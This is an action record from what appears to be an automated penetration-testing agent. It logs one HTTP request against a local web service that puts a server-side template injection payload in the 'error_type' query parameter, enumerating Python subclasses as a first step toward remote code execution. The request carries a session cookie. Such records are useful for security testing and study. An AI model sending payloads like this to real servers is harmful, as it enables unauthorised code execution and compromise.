# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 无子类列表则尝试request.environ或切换/profile端点","directly_call_identifier":"ssti_rce_self_subclasses_enumerate","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4","https":"auto","keyword":"subclasses","method":"GET","query-params":"error_type={{self.__class__.__bases__[0].__subclasses__()}}\u0026error_message=test","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32788/error"},"next_movements":[{"id":"ssti_rce_iterate","op":"doing"}]}
```

